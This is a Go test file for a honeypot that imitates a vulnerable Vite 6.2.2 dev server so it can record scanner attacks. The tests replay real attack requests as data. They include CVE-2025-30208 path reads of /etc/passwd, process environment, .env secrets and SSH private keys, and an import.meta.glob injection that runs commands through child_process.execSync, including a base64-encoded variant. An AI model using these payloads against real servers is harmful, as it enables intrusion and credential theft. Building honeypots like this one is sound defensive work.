package vite

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"io/fs"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/vfs"
	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

func testApp() *App {
	return New(&Install{
		Started: time.Now().Add(-time.Hour), Hostname: "gpu-01", Title: "GPU Fleet Dashboard", Name: "fleet-dash",
		Dir: "/home/mchen/fleet-dash", Node: "/usr/bin/node", Account: webapp.Account{Name: "mchen", UID: 1002, GID: 1002}, PID: 2211, PPID: 2190,
	})
}

type recorder struct{ runs []string }

func (r *recorder) run(method, user, cmd string) (stdout, stderr string) {
	r.runs = append(r.runs, method+"|"+user+"|"+cmd)
	if strings.Contains(cmd, "/missing") {
		return "", "cat: /missing: No such file or directory\n"
	}
	if cmd == "" {
		return "", ""
	}
	return "out<" + cmd + ">", ""
}

func get(a *App, rec *recorder, target string) webapp.Response {
	r := httptest.NewRequest(http.MethodGet, target, http.NoBody)
	r.Host = "192.0.2.10:5173"
	r.Header.Set("Accept", "*/*")
	return a.Respond(r, nil, rec.run)
}

// seededApp returns testApp installed in a persona, whose shell reads its files.
func seededApp() *App {
	a := testApp()
	a.Seed(map[string]*vfs.Node{"/": {Mode: fs.ModeDir | 0o755}}, time.Now().AddDate(0, 0, -20))
	return a
}

func TestFS(t *testing.T) {
	a, rec := seededApp(), &recorder{}
	if r := get(a, rec, "/@fs/etc/passwd"); r.Status != http.StatusForbidden || !strings.Contains(string(r.Body), "outside of Vite serving allow list") {
		t.Errorf("plain /@fs = %d %q", r.Status, r.Body)
	}
	if len(rec.runs) != 0 {
		t.Errorf("refused read ran %q", rec.runs)
	}
	for _, target := range []string{"/@fs/proc/self/environ?raw??", "/@fs/etc/passwd?import&raw??"} {
		rec.runs = nil
		r := get(a, rec, target)
		path := strings.TrimPrefix(target[:strings.IndexByte(target, '?')], "/@fs")
		path = strings.Replace(path, "/proc/self/", "/proc/2211/", 1) // node's own process
		if want := `export default "out<cat -- '` + path + `'>"`; r.Status != http.StatusOK || moduleCode(t, r) != want ||
			r.Header.Get("Content-Type") != "text/javascript" {
			t.Errorf("%s = %d %q, want %q", target, r.Status, r.Body, want)
		}
		if len(rec.runs) != 1 || !strings.HasPrefix(rec.runs[0], "vite-fs|mchen|cat -- ") {
			t.Errorf("%s ran %q", target, rec.runs)
		}
	}
	rec.runs = nil
	get(a, rec, "/@fs/proc/self/environ?raw??")
	if len(rec.runs) != 1 || rec.runs[0] != "vite-fs|mchen|cat -- '/proc/2211/environ'" {
		t.Errorf("/proc/self read ran %q, want node's own /proc/2211", rec.runs)
	}
	if r := get(a, rec, "/@fs/missing?raw??"); r.Status != http.StatusInternalServerError ||
		!strings.Contains(string(r.Body), `"ENOENT: no such file or directory, open '/missing'"`) {
		t.Errorf("missing file = %d %q", r.Status, r.Body)
	}
	// A request from inside the persona with no file reader finds nothing.
	r := httptest.NewRequest(http.MethodGet, "/@fs/etc/passwd?raw??", http.NoBody)
	r.Host = "localhost:5173"
	if r := a.Respond(r, nil, nil); r.Status != http.StatusInternalServerError {
		t.Errorf("local read = %d", r.Status)
	}
}

// TestFSUnseeded replays CVE-2025-30208 reads against a dev server no
// persona was seeded with, as on a host that answers the probe without
// running vite: its own files come from memory, anything else from the shell.
func TestFSUnseeded(t *testing.T) {
	a, rec := testApp(), &recorder{}
	r := get(a, rec, "/@fs/proc/self/environ?raw??")
	if body := string(r.Body); r.Status != http.StatusOK || !strings.HasPrefix(body, `export default "SHELL=/bin/bash\u0000`) ||
		!strings.Contains(body, `npm_lifecycle_event=dev\u0000`) || !strings.Contains(body, "PWD=/home/mchen/fleet-dash") {
		t.Errorf("environ = %d %q", r.Status, body)
	}
	if len(rec.runs) != 1 || rec.runs[0] != "vite-fs|mchen|" {
		t.Errorf("environ ran %q, want only a recorded read", rec.runs)
	}
	for target, want := range map[string]string{
		"/@fs/proc/self/cmdline?raw??":                       `"/usr/bin/node\u0000/home/mchen/fleet-dash/node_modules/.bin/vite\u0000--host\u0000"`,
		"/@fs/home/mchen/fleet-dash/.env.local?import&raw??": "VITE_API_TOKEN=",
		"/@fs/proc/2211/cwd/package.json?import&raw??":       `\"name\": \"fleet-dash\"`,
		"/@fs/home/mchen/fleet-dash/package.json":            `"dev": "vite --host"`, // inside the allow list, and so as it is
	} {
		if r := get(a, rec, target); r.Status != http.StatusOK || !strings.Contains(string(r.Body), want) {
			t.Errorf("%s = %d %q, want %q", target, r.Status, r.Body, want)
		}
	}
	for target, want := range map[string]string{
		"/@fs/proc/self/maps?raw??": "ENOENT: no such file or directory, open", "/@fs/proc/self?raw??": "EISDIR: illegal operation on a directory, read\"",
	} {
		if r := get(a, rec, target); r.Status != http.StatusInternalServerError || !strings.Contains(string(r.Body), want) {
			t.Errorf("%s = %d %q, want %q", target, r.Status, r.Body, want)
		}
	}
	rec.runs = nil
	for target, cmd := range map[string]string{
		"/@fs/etc/passwd?raw??":             "cat -- '/etc/passwd'",
		"/@fs/proc/self/exe?raw??":          "cat -- '/usr/bin/node'", // a link out of /proc/PID
		"/@fs/proc/1/environ?raw??":         "cat -- '/proc/1/environ'",
		"/@fs/home/mchen/.ssh/id_rsa?raw??": "cat -- '/home/mchen/.ssh/id_rsa'",
	} {
		rec.runs = nil
		get(a, rec, target)
		if len(rec.runs) != 1 || rec.runs[0] != "vite-fs|mchen|"+cmd {
			t.Errorf("%s ran %q, want %q", target, rec.runs, cmd)
		}
	}
}

// TestGlobInjection replays the import.meta.glob probe scanners send through
// the externalized-module id, and a follow-up that runs a command.
func TestGlobInjection(t *testing.T) {
	a, rec := testApp(), &recorder{}
	if r := get(a, rec, "/@id/__vite-browser-external:fs"); r.Status != http.StatusOK ||
		!strings.Contains(string(r.Body), `Module "fs" has been externalized for browser compatibility`) || len(rec.runs) != 0 {
		t.Errorf("external fs = %d %q, ran %q", r.Status, r.Body, rec.runs)
	}
	probe := "/@id/__vite-browser-external:%60)%3B%7D%7D)%3Bimport.meta.glob(%27a%27,%7B%5B%60$%7B%7BtoString:Function%60return%22V0%22+%22_HIT%22%60%7D%7D%60%5D:1%7D)%3B" +
		"var%20z=new%20Proxy(%7B%7D,%7Bget(_,k)%7Bthrow%20new%20Error(%60?import"
	// decodeURI leaves %3B escaped, so this probe's glob call runs into the B
	// and Vite 6.2.2 serves the module unexpanded.
	if r := get(a, rec, probe); r.Status != http.StatusOK || !strings.Contains(string(r.Body), "`)%3B}})%3Bimport.meta.glob(") {
		t.Errorf("escaped probe = %d %q", r.Status, r.Body)
	}
	rec.runs = nil
	r := get(a, rec, strings.ReplaceAll(probe, "%3B", ";"))
	if r.Status != http.StatusInternalServerError || !strings.Contains(string(r.Body), `Unknown glob option \"V0_HIT\"`) {
		t.Errorf("probe = %d %q", r.Status, r.Body)
	}
	if len(rec.runs) != 1 || rec.runs[0] != "vite-glob|mchen|" {
		t.Errorf("probe ran %q", rec.runs)
	}
	rec.runs = nil
	exploit := "/@id/__vite-browser-external:%60);import.meta.glob('a',%7B%5B%60$%7B%7BtoString:Function%60return%20" +
		"process.getBuiltinModule('child_process').execSync('id').toString()%60%7D%7D%60%5D:1%7D);(%60?import"
	r = get(a, rec, exploit)
	if len(rec.runs) != 1 || rec.runs[0] != "vite-glob|mchen|id" {
		t.Errorf("exploit ran %q", rec.runs)
	}
	if want := `Unknown glob option \"out\u003cid>\"`; r.Status != http.StatusInternalServerError || !strings.Contains(string(r.Body), want) {
		t.Errorf("exploit = %d %q, want output %s in the error", r.Status, r.Body, want)
	}
	// vite is an ES module: there is no process.mainModule to require with.
	rec.runs = nil
	r = get(a, rec, strings.Replace(exploit, "process.getBuiltinModule(", "process.mainModule.require(", 1))
	if want := "Vite is unable to parse the glob options as the value is not static"; r.Status != http.StatusInternalServerError ||
		!strings.Contains(string(r.Body), want) || len(rec.runs) != 1 || rec.runs[0] != "vite-glob|mchen|" {
		t.Errorf("mainModule exploit = %d %q, ran %q", r.Status, r.Body, rec.runs)
	}
	// A command wrapped in Buffer.from(...,'base64').toString(), as scanners
	// commonly send, decodes and runs as node would compute it.
	rec.runs = nil
	b64 := strings.Replace(exploit, "execSync('id')",
		"execSync(globalThis.Buffer.from('aWQ=','base64').toString())", 1)
	r = get(a, rec, b64)
	if want := `Unknown glob option \"out\u003cid>\"`; r.Status != http.StatusInternalServerError ||
		!strings.Contains(string(r.Body), want) || len(rec.runs) != 1 || rec.runs[0] != "vite-glob|mchen|id" {
		t.Errorf("base64 exploit = %d %q, ran %q", r.Status, r.Body, rec.runs)
	}
}

// moduleCode returns the code of a JavaScript response, checking that its
// source map, which every one of vite's has, holds the same.
func moduleCode(t *testing.T, r webapp.Response) string {
	t.Helper()
	code, encoded, ok := strings.Cut(string(r.Body), "\n//# sourceMappingURL=data:application/json;base64,")
	if !ok {
		t.Errorf("module %q has no source map", r.Body)
		return code
	}
	data, err := base64.StdEncoding.DecodeString(encoded)
	if err != nil {
		t.Errorf("source map: %v", err)
	}
	var m struct{ SourcesContent []string }
	if err := json.Unmarshal(data, &m); err != nil || len(m.SourcesContent) != 1 || m.SourcesContent[0] != code {
		t.Errorf("source map %s does not hold %q: %v", data, code, err)
	}
	return code
}

func TestPagesAndMethods(t *testing.T) {
	a, rec := testApp(), &recorder{}
	if r := get(a, rec, "/"); r.Status != http.StatusOK || !strings.Contains(string(r.Body), `<script type="module" src="/@vite/client">`) {
		t.Errorf("GET / = %d %q", r.Status, r.Body)
	}
	if r := get(a, rec, "/@vite/client"); r.Status != http.StatusOK || !strings.HasPrefix(string(r.Body), `import "/node_modules/vite/dist/client/env.mjs";`) {
		t.Errorf("client = %d", r.Status)
	}
	r := httptest.NewRequest(http.MethodPost, "/_next/mcp", strings.NewReader("{}"))
	r.Host = "192.0.2.10:5173"
	if w := a.Respond(r, nil, rec.run); w.Status != http.StatusNotFound || len(w.Body) != 0 {
		t.Errorf("POST = %d %q", w.Status, w.Body)
	}
	r.Method = http.MethodOptions
	if w := a.Respond(r, nil, rec.run); w.Status != http.StatusNoContent || w.Header.Get("Access-Control-Allow-Methods") != "GET,HEAD,PUT,PATCH,POST,DELETE" {
		t.Errorf("OPTIONS = %d %v", w.Status, w.Header)
	}
	r.Method, r.Host = http.MethodGet, "gpu.example.com"
	if w := a.Respond(r, nil, rec.run); w.Status != http.StatusForbidden ||
		!strings.HasPrefix(string(w.Body), `Blocked request. This host ("gpu.example.com") is not allowed.`) {
		t.Errorf("rebinding check = %d %q", w.Status, w.Body)
	}
}

// TestRequests checks which answer vite's middlewares come to for requests
// scanners send. Each was made of a real Vite 6.2.2.
func TestRequests(t *testing.T) {
	const page, refused, failed = "<title>GPU Fleet Dashboard</title>", "<h1>403 Restricted</h1>", "const error = {"
	project := "/@fs/home/mchen/fleet-dash"
	for _, tt := range []struct {
		target string
		status int
		want   string
	}{
		{"/", 200, page},
		{"/src", 200, page},
		{"/index.php?s=/a", 200, page},
		{"/.git/config", 200, page},
		{"/favicon.ico", 404, ""},
		{"/@id/x", 200, page},
		{"/@id/fs", 200, `Module "fs" has been externalized`},
		{"/node_modules/.vite/deps/nope.js", 404, ""},
		{"/package.json", 200, `"name": "fleet-dash"`},
		{"/.env.local", 403, refused},
		{"/src/%2e%2e/.env.local", 403, refused},
		{project + "/.env.local?raw??", 403, refused}, // .local is not a script, so it is never loaded
		{project + "/.env.local?import&raw??", 200, `export default "VITE_API_URL=`},
		{project + "/package.json?raw??", 200, "{\n  \"name\""},
		{project, 500, "EISDIR: illegal operation on a directory, read /home/mchen/fleet-dash"},
		{"/src/main.js", 200, `import App from "/src/App.vue"`},
		{"/src/App.vue", 200, `__vite__createHotContext("/src/App.vue")`},
		{"/@fs/etc/passwd", 403, refused},
		{"/@fs/etc/passwd?raw", 403, refused},
		{"/@fs/etc/passwd?raw????", 403, refused},
		{"/@fs/etc/passwd?url??", 200, `export default "/@fs/etc/passwd"`},
		{"/@fs/etc/passwd?raw??", 200, `export default "root:`},
		{"/@fs/etc/passwd?import&raw??", 200, `export default "root:`},
		{"/@fs/etc/passwd?.svg?.wasm?init", 200, "data:application/octet-stream;base64,cm9vdDp4"},
		{"/@fs/etc/passwd?import&?inline=1.wasm?init", 200, "data:application/octet-stream;base64,cm9vdDp4"},
		{"/@fs/etc/shadow?raw??", 500, "EACCES: permission denied, open '/etc/shadow'"},
		{"/@fs/etc/shadow", 200, page},
		{"/@fs/etc/nope", 200, page},
		{"/@fs/etc/nope?raw??", 500, "ENOENT: no such file or directory, open '/etc/nope'"},
		{"/@fs/etc?raw??", 500, failed},
		{"/../../../etc/passwd?raw??", 200, `export default "root:`},
		{"/%ff", 500, "URI malformed"},
	} {
		r := httptest.NewRequest(http.MethodGet, "/", http.NoBody)
		r.RequestURI, r.Host = tt.target, "192.0.2.10:5173"
		r = webapp.WithFileReader(r, func(_, p string) ([]byte, error) {
			switch p {
			case "/etc/passwd":
				return []byte("root:x:0:0:root:/root:/bin/bash\n"), nil
			case "/etc/shadow":
				return nil, vfs.ErrPerm
			case "/etc":
				return nil, vfs.ErrIsDir
			default:
				return nil, vfs.ErrNotExist
			}
		})
		if got := testApp().Respond(r, nil, nil); got.Status != tt.status || !strings.Contains(string(got.Body), tt.want) ||
			tt.want == "" && len(got.Body) > 0 {
			t.Errorf("%s = %d %.300q, want %d %q", tt.target, got.Status, got.Body, tt.status, tt.want)
		}
	}
}

func TestTransformErrorHeaders(t *testing.T) {
	a := testApp()
	r := httptest.NewRequest(http.MethodGet, "/src/main.js", http.NoBody)
	w := httptest.NewRecorder()
	webapp.Write(w, r, a.errorPage(&viteError{Message: "Transform failed"}))
	if w.Code != http.StatusInternalServerError || !strings.Contains(w.Body.String(), "Transform failed") {
		t.Fatalf("transform error = %d %q", w.Code, w.Body.String())
	}
	header := w.Result().Header
	for _, name := range []string{"ETag", "Cache-Control", "Content-Type"} {
		if got := header.Get(name); got != "" {
			t.Errorf("transform error sent %s: %q", name, got)
		}
	}
	if got, want := header.Get("Content-Length"), strconv.Itoa(w.Body.Len()); got != want {
		t.Errorf("Content-Length = %q, want %q", got, want)
	}
}

func TestSeed(t *testing.T) {
	a := testApp()
	nodes := map[string]*vfs.Node{
		"/":           {Mode: fs.ModeDir | 0o755},
		"/home":       {Mode: fs.ModeDir | 0o755},
		"/home/mchen": {Mode: fs.ModeDir | 0o750, Owner: "mchen", Group: "mchen"},
	}
	a.Seed(nodes, time.Now().AddDate(0, 0, -20))
	for _, p := range []string{"/home/mchen/fleet-dash/package.json", "/home/mchen/fleet-dash/.env.local", "/home/mchen/fleet-dash/node_modules/vite/package.json"} {
		n, ok := nodes[p]
		if !ok || n.Owner != "mchen" {
			t.Errorf("%s = %+v", p, n)
		}
	}
	if n := nodes["/home/mchen/fleet-dash/node_modules/vite/package.json"]; n == nil || !strings.Contains(string(n.Data), `"version": "`+Version+`"`) {
		t.Errorf("vite package.json = %+v", n)
	}
}

// TestCaptured compares whole bodies, source maps and stack traces included,
// with what Vite 6.2.2 on Node 22 answered for a project in the same place.
func TestCaptured(t *testing.T) {
	const shells = "# List of acceptable shells for chpass(1).\n# Ftpd will not allow users to connect who are not using\n" +
		"# one of these shells.\n\n/bin/bash\n/bin/csh\n/bin/dash\n/bin/ksh\n/bin/sh\n/bin/tcsh\n/bin/zsh\n"
	for file, target := range map[string]string{
		"raw.js":            "/@fs/etc/shells?raw??",
		"wasm.js":           "/@fs/etc/shells?.svg?.wasm?init",
		"enoent-asset.html": "/@fs/nope?.svg?.wasm?init",
		"eisdir.html":       "/@fs/home/mchen/fleet-dash",
	} {
		want, err := os.ReadFile(filepath.Join("testdata", file))
		if err != nil {
			t.Fatal(err)
		}
		r := httptest.NewRequest(http.MethodGet, target, http.NoBody)
		r.Host = "192.0.2.10:5173"
		r = webapp.WithFileReader(r, func(_, p string) ([]byte, error) {
			if p == "/etc/shells" {
				return []byte(shells), nil
			}
			return nil, vfs.ErrNotExist
		})
		if got := testApp().Respond(r, nil, nil); !bytes.Equal(got.Body, want) {
			t.Errorf("%s = %q, want %q", target, got.Body, want)
		}
	}
}
